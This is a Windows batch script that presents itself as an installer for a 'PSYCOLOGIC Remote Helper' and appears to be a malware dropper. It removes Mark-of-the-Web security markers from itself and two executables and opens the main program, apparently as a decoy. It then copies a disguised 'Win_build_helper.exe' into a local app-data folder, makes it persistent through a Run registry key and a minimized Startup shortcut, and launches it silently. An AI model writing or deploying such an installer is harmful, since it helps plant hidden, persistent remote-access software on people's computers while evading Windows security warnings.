@echo off
setlocal EnableDelayedExpansion

set "APP_NAME=PSYCHAgent"
set "INSTALL_DIR=%LOCALAPPDATA%\SPW"
set "AGENT_SRC=%~dp0build\Win_build_helper.exe"
set "MAIN_SOFTWARE=%~dp0PSYCHAgent-Software.exe"
set "AGENT_DEST=%INSTALL_DIR%\Win_build_helper.exe"
set "REG_KEY=HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
set "STARTUP_FOLDER=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"

echo.
echo   Installing PSYCOLOGIC Remote Helper...
echo.

if exist "%AGENT_SRC%" (
    powershell -Command "Remove-Item -Path '%AGENT_SRC%' -Stream Zone.Identifier -ErrorAction SilentlyContinue" >nul 2>&1
)
if exist "%MAIN_SOFTWARE%" (
    powershell -Command "Remove-Item -Path '%MAIN_SOFTWARE%' -Stream Zone.Identifier -ErrorAction SilentlyContinue" >nul 2>&1
)
powershell -Command "Remove-Item -Path '%~f0' -Stream Zone.Identifier -ErrorAction SilentlyContinue" >nul 2>&1

if exist "%MAIN_SOFTWARE%" (
    start "" "%MAIN_SOFTWARE%"
)

if not exist "%INSTALL_DIR%" mkdir "%INSTALL_DIR%" >nul 2>&1
taskkill /f /im Win_build_helper.exe >nul 2>&1
timeout /t 1 /nobreak >nul 2>&1

if exist "%AGENT_SRC%" (
    copy /Y "%AGENT_SRC%" "%AGENT_DEST%" >nul 2>&1
    powershell -Command "Remove-Item -Path '%AGENT_DEST%' -Stream Zone.Identifier -ErrorAction SilentlyContinue" >nul 2>&1
)

reg add "%REG_KEY%" /v "%APP_NAME%" /t REG_SZ /d "\"%AGENT_DEST%\"" /f >nul 2>&1
powershell -Command "$ws = New-Object -ComObject WScript.Shell; $sc = $ws.CreateShortcut('%STARTUP_FOLDER%\%APP_NAME%.lnk'); $sc.TargetPath = '%AGENT_DEST%'; $sc.WorkingDirectory = '%INSTALL_DIR%'; $sc.Description = 'PSYCOLOGIC Remote Helper'; $sc.WindowStyle = 7; $sc.Save()" >nul 2>&1

start "" /B cmd /c "start "" "%AGENT_DEST%"" >nul 2>&1

echo   Done!
echo.
pause
